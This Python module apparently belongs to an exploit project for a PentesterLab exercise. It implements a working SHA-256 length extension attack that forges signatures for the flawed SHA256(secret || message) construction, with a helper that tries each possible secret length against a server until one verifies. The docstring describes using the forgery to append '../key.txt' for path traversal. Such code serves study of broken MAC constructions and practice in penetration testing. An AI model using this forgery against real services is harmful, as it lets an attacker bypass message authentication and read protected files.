"""SHA-256 hash length extension attack.

Some applications authenticate a message with ``signature = SHA256(secret || message)``
and treat the secret as a shared key. This construction is broken: because SHA-256
is a Merkle-Damgard hash, its digest *is* its full internal state. Anyone who knows
``message`` and ``signature`` -- but **not** the secret -- can compute a valid
signature for ``message || glue_padding || append`` for arbitrary ``append``.

This module implements that forgery. The only unknown is the secret's length; a
caller who does not know it can iterate over candidate lengths (see
:func:`forge_candidates`) and let the server confirm the right one.

The classic vulnerable service is PentesterLab's "Simple Sign 3000", which signs a
``filename`` parameter and serves the file; a forged signature lets an attacker
append ``../key.txt`` and traverse out of the intended directory. That end-to-end
exploit lives in ``exploit_simple_sign.py``.
"""

from __future__ import annotations

from dataclasses import dataclass

from sha256 import sha256_from_state, sha256_padding, state_from_digest


@dataclass
class Forgery:
    """A forged (message, signature) pair for one guessed key length."""

    key_length: int
    #: The bytes the victim must hash: original_message + glue_padding + append.
    forged_message: bytes
    #: A valid signature for ``forged_message`` under the unknown secret.
    forged_signature: str

    @property
    def glue_padding(self) -> bytes:
        """The Merkle-Damgard padding wedged between the message and the append."""
        return sha256_padding(self.key_length + self._original_len)

    _original_len: int = 0


def extend(
    original_signature: str,
    original_message: bytes,
    append: bytes,
    key_length: int,
) -> Forgery:
    """Forge a signature for ``original_message || glue_padding || append``.

    :param original_signature: ``SHA256(secret || original_message)`` as hex.
    :param original_message: the message whose signature is known.
    :param append: attacker-controlled bytes to append after the glue padding.
    :param key_length: guessed length in bytes of the unknown secret.
    :returns: a :class:`Forgery` carrying the new message and its valid signature.
    """
    if isinstance(original_message, str):
        original_message = original_message.encode()
    if isinstance(append, str):
        append = append.encode()

    # What the original hasher absorbed before emitting original_signature:
    # secret (key_length bytes) + original_message, then its own padding.
    prefix_len = key_length + len(original_message)
    glue_padding = sha256_padding(prefix_len)

    # After that padding, exactly (prefix_len + len(glue_padding)) bytes have been
    # absorbed -- a whole number of 64-byte blocks. Resume from the recovered state.
    already_hashed = prefix_len + len(glue_padding)
    state = state_from_digest(original_signature)
    forged_signature = sha256_from_state(state, already_hashed, append)

    forged_message = original_message + glue_padding + append
    forgery = Forgery(
        key_length=key_length,
        forged_message=forged_message,
        forged_signature=forged_signature,
    )
    forgery._original_len = len(original_message)
    return forgery


def forge_candidates(
    original_signature: str,
    original_message: bytes,
    append: bytes,
    min_key_length: int = 0,
    max_key_length: int = 64,
):
    """Yield a :class:`Forgery` for each key length in ``[min, max]`` inclusive.

    When the secret length is unknown, try every candidate against the server; the
    one that verifies reveals the length and grants the forged access.
    """
    for key_length in range(min_key_length, max_key_length + 1):
        yield extend(original_signature, original_message, append, key_length)
